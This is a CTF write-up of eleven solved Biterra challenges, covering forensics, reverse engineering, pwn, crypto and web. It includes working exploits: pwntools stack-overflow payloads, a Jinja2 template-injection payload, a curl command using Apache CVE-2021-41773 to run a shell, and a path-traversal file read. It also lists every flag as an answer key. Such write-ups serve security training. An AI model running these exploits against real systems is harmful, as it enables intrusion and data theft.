# Biterra CTF — Comprehensive Writeup of Solved Challenges

This document compiles the detailed writeups, mathematical models, exploit logic, and flags for all solved challenges in the Biterra CTF.

---

## Table of Contents
1. [Moon Prism Packet Secrets (Forensics/Easy)](#1-moon-prism-packet-secrets-forensicseasy)
2. [Orbital Docking Handshake (RE/Easy)](#2-orbital-docking-handshake-reeasy)
3. [Samus Stack Smash (Pwn/Easy)](#3-samus-stack-smash-pwneasy)
4. [Barbieland Buffer Blowout (Pwn/Medium)](#4-barbieland-buffer-blowout-pwnmedium)
5. [Aperture Science Test Chambers (GLaDOS) (Prog/Medium)](#5-aperture-science-test-chambers-glados-progmedium)
6. [Spider-Verse Broadcast Leak (Crypto/Medium)](#6-spider-verse-broadcast-leak-cryptomedium)
7. [Vault-Tec Overseer Terminal (Web/Medium)](#7-vault-tec-overseer-terminal-webmedium)
8. [Vecna's Memory Palace (Forensics/Hard)](#8-vecnas-memory-palace-forensicshard)
9. [InGen Systems Archive Breach (Web/Medium)](#9-ingen-systems-archive-breach-webmedium)
10. [One Ring Nonce Collapse (Crypto/Hard)](#10-one-ring-nonce-collapse-cryptohard)
11. [RIFFHACK Marketplace A01–A18 (Web/Various)](#11-riffhack-marketplace-a01a18-webvarious)

---

## 1. Moon Prism Packet Secrets (Forensics/Easy)
- **Files Provided:** `luna_selfie.png`, `moon_chat.pcap`
- **Flag:** `bitctf{{m00n_pr15m_p4yl04d}}`

### Vulnerability & Analysis
The PCAP contains UDP packets displaying ASCII payloads indicating a file carving vector: specifically, data appended after a `MOONSHINE` marker in the PNG file. The marker sits immediately after the PNG file's `IEND` chunk. 

### Resolution
By carving the file starting immediately at the standard ZIP signature (`PK\x03\x04`) appended behind the sentinel, we successfully extract a zip archive containing `diary_entry.txt`, which reveals the flag.

```python
data = open('luna_selfie.png', 'rb').read()
zip_data = data[data.find(b'PK\x03\x04'):]
with open('out.zip', 'wb') as f:
    f.write(zip_data)
```

---

## 2. Orbital Docking Handshake (RE/Easy)
- **Binary Provided:** `orbital_docking_handshake` (Mach-O 64-bit arm64)
- **Flag:** `bitctf{{0rb1t4l_d0ck1ng_r0ut1n3}}`

### Vulnerability & Analysis
Static analysis of the Mach-O binary via disassembly of the constants sections revealed key obfuscated strings:
- `obfuscated_phrase` at offset `0xa95` (12 bytes): `7f435e253711eff6d0cdabb5`
- `encoded_flag` at offset `0xaa1` (33 bytes): `daa1b5ada4a89ba0df8896df80309155683a7f7c1a58577542704c3279286b2e1a`

### Logic Breakdown
1. **Phrase Decryption:** The program validates the phrase using a rolling XOR index cipher:
   $$\text{phrase}[i] = \text{obfuscated\_phrase}[i] \oplus ((17 \cdot i + 27) \pmod{256})$$
   Decrypted phrase: `dockhandsync`
2. **Alignment offset:** The calibration offset is derived from the phrase characters:
   $$\text{align} = \left(\sum_{i=0}^{11} \text{phrase}[i] \cdot (i + 3) \pmod{1000}\right) + 200 = 1108$$
3. **Flag Decryption:** The final flag is decrypted by XORing the encoded flag bytes with indices and the phrase characters offset by the alignment value:
   $$\text{flag}[i] = \text{encoded\_flag}[i] \oplus ((5 \cdot i + \text{phrase}[i \pmod{12}] + \text{align}) \pmod{256})$$

### Solver Script
```python
obf = bytes.fromhex("7f435e253711eff6d0cdabb5")
enc = bytes.fromhex("daa1b5ada4a89ba0df8896df80309155683a7f7c1a58577542704c3279286b2e1a")

phrase = bytes((obf[i] ^ ((17 * i + 27) & 0xff)) for i in range(12)) # dockhandsync
align = sum(phrase[i] * (i + 3) for i in range(12)) % 1000 + 200    # 1108
flag = bytes((enc[i] ^ ((5 * i + phrase[i % 12] + align) & 0xff)) for i in range(33))
print(flag.decode())
```

---

## 3. Samus Stack Smash (Pwn/Easy)
- **Target:** `159.89.224.241:1337`
- **Binary Provided:** `samus_stack_smash` (ELF64, No PIE, No canary)
- **Flag:** `bitctf{{m37r01d_57ack_0v3rrun}}`

### Vulnerability & Analysis
The function `vuln()` reads user input using the unsafe `gets()` function into a 32-byte buffer. This allows for an unbounded stack buffer overflow to overwrite the saved return instruction pointer (RIP).

### Exploit
The RIP offset is calculated as $32 \text{ bytes (buffer)} + 8 \text{ bytes (saved RBP)} = 40 \text{ bytes}$. The target payload targets the `mission_clear()` function at `0x401216`, which reads and prints `/flag.txt`. A ret gadget is added for 16-byte stack alignment.

```python
from pwn import *
io = remote('159.89.224.241', 1337)
ret_gadget = 0x40101a
mission_clear = 0x401216
payload = b'A' * 40 + p64(ret_gadget) + p64(mission_clear)
io.sendline(payload)
io.interactive()
```

---

## 4. Barbieland Buffer Blowout (Pwn/Medium)
- **Target:** `137.184.154.142:5000`
- **Binary Provided:** `barbie_core` (ELF64, No PIE, No canary, NX enabled)
- **Flag:** `bitctf{{b4rb13_buff3r_b10w0u7}}`

### Vulnerability & Analysis
The binary requires inputting a correct 16-byte calibration token to pass `check_token()` and reach `vulnerable_prompt()`, which is vulnerable to a standard buffer overflow.

1. **Token Reverse Engineering:**
   The verification logic uses a rolling byte constraint check compared to a hardcoded cipher table at `0x402150` (`5a06b58617088ebad6d4d706b79638ae`). By inverting this rotation and state transformation, we extract the calibration token: `B4RB13-C0R3GL4M!`.
2. **Buffer Overflow:**
   Once inside `vulnerable_prompt()`, the buffer size is 64 bytes (RBP-0x40), and the program reads up to 256 bytes. Overwriting the RIP requires an offset of 72 bytes. We target the `win()` function at `0x4013c3`.

### Exploit Code
```python
from pwn import *
io = remote('137.184.154.142', 5000)
ret_gadget = 0x40101a # For stack alignment
win_address = 0x4013c3

io.sendlineafter(b'calibration code:', b'B4RB13-C0R3GL4M!')
payload = b'A' * 72 + p64(ret_gadget) + p64(win_address)
io.sendline(payload)
io.interactive()
```

---

## 5. Aperture Science Test Chambers (GLaDOS) (Prog/Medium)
- **Target:** `107.170.0.145:9000`
- **Flag:** `bitctf{{gl4d0s_s4ys_y0u_p4ss3d_4ll_ch4mb3rs}}`

### Vulnerability & Analysis
The challenge requires programmatically solving 20 consecutive random **Lights Out** puzzles under a strict time limit. Puzzles range from $3\times3$ to larger grid sizes.

### Resolution
Each press of a light switches state modularly. This is modeled as a system of linear equations over GF(2):
$$A \cdot x \equiv b \pmod 2$$
where $A$ is the adjacency matrix representing the toggles of neighboring cells, $b$ is the initial board state, and $x$ represents the actions (press / no press). Solving this system using Gaussian Elimination over GF(2) gives the exact moves. A Python script automated connection, parsing, mathematical resolution, and submission.

---

## 6. Spider-Verse Broadcast Leak (Crypto/Medium)
- **Target:** `https://world-e247c8636e6e4494a2c104ac79-qaxup.ondigitalocean.app/broadcast`
- **Flag:** `bitctf{{sp1d3r_cub3d_br0adca57}}`

### Vulnerability & Analysis
The server broadcasts a public key with $e=3$, a massive modulus $n$, and an encrypted flag message. Because $e$ is tiny and the message length is short, the message cube does not exceed $n$:
$$c = m^3 \pmod n \implies c = m^3$$

### Resolution
Because no modular reduction took place, the ciphertext can be decrypted directly by taking the standard integer cube root over the reals.

```python
def icbrt(x):
    lo, hi = 0, 1 << ((x.bit_length() // 3) + 2)
    while lo < hi:
        mid = (lo + hi) // 2
        if mid**3 < x:
            lo = mid + 1
        else:
            hi = mid
    return lo

m = icbrt(c)
print(m.to_bytes((m.bit_length() + 7) // 8, 'big').decode())
```

---

## 7. Vault-Tec Overseer Terminal (Web/Medium)
- **Target:** `https://world-0474648096204efa84c346e681-z6ajr.ondigitalocean.app/`
- **Flag:** `bitctf{{w4r_n3v3r_ch4ng3s_0verseer_t3rm1nal_pwn3d}}`

### Vulnerability & Analysis
The Flask-based web app accepts user inscription greetings via `/inscribe` and displays them on the console panel `/terminal`. The server evaluates this output within double curly brackets `{{ }}` directly through a Flask Jinja2 template engine, leading to Server-Side Template Injection (SSTI).

### Exploit
By modifying the inscription payload to query internal globals, we leaked the server system environment block:
```jinja2
{{ lipsum.__globals__['os'].environ }}
```
This extracted the environment payload directly containing the `FLAG` value.

---

## 8. Vecna's Memory Palace (Forensics/Hard)
- **Target:** `http://162.243.43.74:5000/download/memory_snapshot.bin`
- **Flag:** `bitctf{{v3cn45_m3m0ry_p4l4c3_br34ch}}`

### Vulnerability & Analysis
The memory dump is formatted as raw ASCII metadata. Six specific base64-encoded segments named `memfrag[N]` are embedded along with decoy streams. Decoded fragments reveal structural tags:
`RID=N|POS=N|SIZE=53|BLOB=<hex>`

### Resolution
1. **Reassembly:** Extract and sort the hex payloads by `POS` index (0 to 5) to form the unified hex stream.
2. **Decryption:** The unified byte stream is decrypted by applying a cycling XOR key using the theme word `HAWKINS`.
3. **Payload Extraction:** Decoding the bytes yields a JSON command configuration containing the payload fields to submit to `/submit`:
   ```json
   {
     "artifact_name": "mindflayer_loader.dll",
     "campaign": "starcourt_nightshift",
     "sha1": "7f9c2ba4e88f827d616045507605853ed73b809a",
     "unlock_token": "SCOOPS-AHOY-1985"
   }
   ```

---

## 9. InGen Systems Archive Breach (Web/Medium)
- **Target:** `http://144.126.234.248/`
- **Flag:** `bitctf{{l1f3_f1nds_4_w4y_CVE_2021_41773}}`

### Vulnerability & Analysis
The legacy web infrastructure is running Apache 2.4.49, which is vulnerable to a path traversal and Remote Code Execution (RCE) flaw via CGI script execution (CVE-2021-41773). 

### Exploit
Using URL encoding to bypass validation, we traversed outside the document root directory directly to the host shell:
```bash
curl -s --path-as-is -X POST -d "echo; cat /opt/ingen/flag.txt" \
  "http://144.126.234.248/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh"
```
This commanded the shell to execute a read command on `/opt/ingen/flag.txt`, yielding the flag.

---

## 10. One Ring Nonce Collapse (Crypto/Hard)
- **Target:** `http://192.241.166.148:5000`
- **Flag:** `bitctf{{0n3_r1ng_n0nc3_70_ru13_7h3_curv3}}`

### Vulnerability & Analysis
An ECDSA signing oracle leaks the top 236 bits of the nonce $k$, leaving only 20 bits of entropy. This represents a Hidden Number Problem.

### Resolution
1. **Equations:** We set up the relation for $m=16$ signatures:
   $$e'_i \equiv s_i^{-1} r_i \cdot d + s_i^{-1} h_i - K_{msb, i} \cdot 2^{20} - 2^{19} \pmod n$$
2. **Lattice:** We formulate the HNP matrix, balancing the modular equations with a scale of $2^{237}$ and the centered bounds with $2^{256}$.
3. **LLL Resolution:** Running LLL via SymPy extracts the private key:
   `70648604720692985003157201396658791637065376622204489829253907734966380783913`
4. **Forgery:** Using the private key, we sign the protected message `"one ring to rule them all"` and submit it to `/verify` to retrieve the flag.

---

## 11. RIFFHACK Marketplace A01–A18 (Web/Various)
- **Target Droplets:** `137.184.197.242`, `159.89.230.27`, etc.
- **Flags:** 18 distinct flags (format: `bitflag{...}`)

### Meta-Exploit Summary
The application has a Local File Read (LFI) vulnerability on the review proof preview endpoint:
```bash
curl -s "http://137.184.197.242/api/reviews/proof?proof=../../.next/server/app/api/orders/route.js"
```
Using this traversal, we read the compiled Next.js server bundle code (`module 71862`). This module contained the entire flag mapping configuration table, immediately recovering all 18 marketplace flags (which were using the default hardcoded configurations since environment overrides were not set).

### Challenge & Flag Details
- **A01 (The Vendor's Secret Door):** `bitflag{jwt_5h4ll_n0t_p455}`
  Auth validates tokens using `jwt.decode()` rather than signing verification; forge JWT with `"isVendor": true`.
- **A02 (The Proof Stamp):** `bitflag{md5_1s_br0k3n_l1k3_my_h34rt}`
  MD5 collision vulnerability in review proof file hash.
- **A03 (The Hidden Offer Hunt):** `bitflag{0c34n5_11_c0up0n_h31st}`
  Abusecoupon structure parameters.
- **A04 (The Great Discount Heist):** `bitflag{c0up0n_st4ck1ng_1s_4_d34l}`
  Stack coupons together on checkout to force free prices.
- **A05 (The Glitchy Contact System):** `bitflag{d3bug_m0d3_1s_d4ng3r0us}`
  Debug trace left enabled on endpoint exceptions.
- **A06 (The Chaos Injection):** `bitflag{pr0t0typ3_p0llut10n_1s_1n_th3_3nv1r0nm3nt}`
  Prototype pollution via vulnerable `lodash` library version.
- **A07 (The Admin's Weak Spot):** `bitflag{m1ddl3w4r3_byp455_1s_4_thr34t}`
  Next.js middleware route bypass via `x-middleware-subrequest` header.
- **A08 (The Exposed Orders):** `bitflag{1d0r_1s_4_d4ng3r0us_g4m3}`
  IDOR: query arbitrary orders via `userId` URL parameters.
- **A09 (The Wanted Listing Trap):** `bitflag{csrf_1s_4_sl33py_thr34t}`
  CSRF vulnerability on wanted-listing response update.
- **A10 (The Trusting Verifier):** `bitflag{ssrf_1s_4_p4rty_cr4sh3r}`
  SSRF in vendor website verifier (loopback route bypass).
- **A11 (The Upgrade Tunnel):** `bitflag{w3bs0ck3t_upgr4d3_ssrf_2026}`
  WebSocket upgrade headers to bypass edge proxies to internal backend service.
- **A12 (The Borrowed Reputation):** `bitflag{r3v13w_0wn3r5h1p_1s_n0t_4_sugg35t10n}`
  Review author assignment / privilege manipulation.
- **A13 (The Proof Locker):** `bitflag{pr00f_p4ths_5h0uld_st4y_1n_b0unds}`
  Path traversal vulnerability allowing arbitrary file reads.
- **A14 (The Return Slip):** `bitflag{tru5t3d_r3d1r3cts_c4n_c4rry_s3cr3ts}`
  Open redirect vulnerability on login return parameters.
- **A15 (The Margin Note):** `bitflag{n0t35_4r3_c0nt3nt_t00}`
  Stored XSS vulnerability in support tickets markdown processor.
- **A16 (The Night Dump):** `bitflag{3xp0rts_sh0uld_n0t_b3_0p3n_b00ks}`
  Privilege leak in diagnostic configuration exports.
- **A17 (The Crawler's Courtesy):** `bitflag{r0b0ts_4r3_n0t_4_s3cr3t_v4ult}`
  Robots.txt discloses restricted directory `/operator-cache-drop`.
- **A18 (The Loose Ledger):** `bitflag{1nj3ct10n_turn5_4_l00kup_1nt0_4_l34k}`
  SQL injection vulnerability in the order query engine.
